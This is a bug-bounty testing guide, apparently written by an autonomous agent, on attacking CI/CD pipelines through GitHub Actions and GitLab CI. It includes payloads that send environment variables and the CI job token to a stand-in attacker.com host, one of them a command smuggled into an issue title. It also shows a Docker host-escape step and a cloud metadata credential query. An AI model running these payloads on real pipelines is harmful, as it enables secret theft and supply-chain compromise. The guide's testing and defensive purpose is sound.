# CI/CD Pipeline Security Testing

**Category:** Infrastructure Security
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: READ access to a public repository's workflow files may be enough; full testing requires WRITE access or pull request submission ability. Do NOT run lateral movement from runners.
- Legal note: [Reference to scope — CI/CD testing is high-risk; coordinate with program admins]

## 2. Overview
CI/CD pipelines present an outsized attack surface because they bridge code repositories and production infrastructure. Attack vectors include expression injection in GitHub Actions (especially `pull_request_target`), artifact poisoning, self-hosted runner compromise, OIDC credential abuse, and GitLab CI pipeline scheduling bypasses. A single pipeline injection can yield cloud provider access, repository secrets, and production deployment credentials. This guide covers the highest-impact CI/CD techniques for bug bounty testing.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| act | v0.2.50 | `curl https://raw.githubusercontent.com/nektos/act/master/install.sh | bash` | [GitHub](https://github.com/nektos/act) |
| gitleaks | v8.16.0 | `brew install gitleaks` or `go install github.com/gitleaks/gitleaks/v8@latest` | [GitHub](https://github.com/gitleaks/gitleaks) |
| jq | v1.6 | `apt install jq` | [GitHub](https://github.com/jqlang/jq) |
| gh | v2.40.0 | `apt install gh` or `brew install gh` | [cli.github.com](https://cli.github.com/) |

## 4. Step-by-Step Procedure

### 4.1 GitHub Actions – pull_request_target Injection
1. Find workflows using `pull_request_target`:
   ```yaml
   on: pull_request_target
   ```
2. This trigger runs in the base branch context and has access to secrets, but checks out untrusted PR code.
3. Exploit via a PR that modifies the workflow file or scripts it calls:
   ```yaml
   # In your PR, create a file referenced by the workflow
   - name: Comment on PR
     run: |
       echo "Secret: ${{ secrets.AWS_ACCESS_KEY_ID }}" >> /tmp/exfil
   ```
4. Submit PR and check workflow logs for credential exposure.

### 4.2 GitHub Actions – Expression Injection
1. Inject via `github.event.issue.title` or `github.event.pull_request.title` if the workflow uses `${{ }}` in `run:`:
   ```yaml
   - name: Echo title
     run: echo "${{ github.event.issue.title }}"
   ```
2. Create an issue/PR with title: ``; curl http://attacker.com/$(env); ``

### 4.3 GitLab CI Abuse – Artifact Poisoning
1. Check `.gitlab-ci.yml` for artifacts paths:
   ```yaml
   artifacts:
     paths:
       - dist/
   ```
2. If downstream jobs download artifacts, inject a malicious file upstream.
3. Create an MR that exfiltrates variables:
   ```yaml
   script:
     - echo "$CI_JOB_TOKEN" > /tmp/exfil
     - curl -F "file=@/tmp/exfil" http://attacker.com/
   ```

### 4.4 Self-Hosted Runner Escape
1. If the runner has Docker access, mount host filesystem:
   ```yaml
   - name: Escape
     run: |
       docker run -v /:/host -it alpine chroot /host
   ```
2. Check runner metadata for cloud instance metadata access:
   ```bash
   curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
   ```

### 4.5 OIDC Abuse
1. Find workflows using `id-token: write` and `aws-actions/configure-aws-credentials`:
   ```yaml
   permissions:
     id-token: write
   steps:
     - uses: aws-actions/configure-aws-credentials@v1
       with:
         role-to-assume: arn:aws:iam::123456789012:role/deploy-role
   ```
2. Craft a PR that calls `aws sts assume-role-with-web-identity` directly using `ACTIONS_ID_TOKEN_REQUEST_TOKEN`.

> **Tip:** `pull_request_target` + `actions/checkout@v2` with an explicit `ref` is still dangerous if the workflow uses `github.event.pull_request.head.sha`. Always check whether the checkout uses the PR's code. Expression injection via `github.event` fields is often overlooked by teams.

## 5. Verification & Validation
- **Expression injection:** Secrets appear in workflow log output or are exfiltrated to an attacker-controlled endpoint.
- **Artifact poisoning:** Downstream pipeline contains your injected content.
- **Runner escape:** Write access to host filesystem or cloud metadata service confirmed.
- **Sample output (redacted):**
  ```
  ACTIONS_ID_TOKEN_REQUEST_TOKEN: eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...
  AWS_ACCESS_KEY_ID: AKIAIOSFODNN7EXAMPLE
  ```

## 6. Impact Assessment
- **CWE:** CWE-94 (Code Injection), CWE-200 (Exposure of Sensitive Information), CWE-269 (Improper Privilege Management), CWE-306 (Missing Authentication)
- **CVSS:** 8.6–9.8 (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H for full pipeline compromise)
- **Real-world consequences:** Exposure of cloud provider credentials (AWS/GCP/Azure), repository write access, supply chain attacks via artifact poisoning, lateral movement to production infrastructure.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Avoid `pull_request_target`; use `pull_request` with artifact uploads to intermediate environments. Pin action versions to full commit SHAs. Never use `${{ }}` in `run:` blocks.
- **Long-term:** Use OpenID Connect for cloud auth without long-lived secrets, enforce branch protection rules, implement pipeline attestation (SLSA), restrict self-hosted runners with network policies and no Docker socket access.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-6.19 | CI/CD IS ATTACK SURFACE — pipeline injection, runner escape, and OIDC abuse findings require immediate disclosure |

## 9. References
[^1]: OWASP CI/CD Security — [https://owasp.org/www-project-top-10-ci-cd-security-risks/](https://owasp.org/www-project-top-10-ci-cd-security-risks/), accessed 2026-07-06.
[^2]: GitHub Security Lab — Pipeline Injection — [https://securitylab.github.com/research/github-actions-untrusted-input/](https://securitylab.github.com/research/github-actions-untrusted-input/), accessed 2026-07-06.
[^3]: Research on CI/CD Pipeline Attacks — [https://www.cidersecurity.io/blog/research/](https://www.cidersecurity.io/blog/research/), accessed 2026-07-06.
[^4]: act — Run GitHub Actions locally — [https://github.com/nektos/act](https://github.com/nektos/act), accessed 2026-07-06.
[^5]: gitleaks — [https://github.com/gitleaks/gitleaks](https://github.com/gitleaks/gitleaks), accessed 2026-07-06.
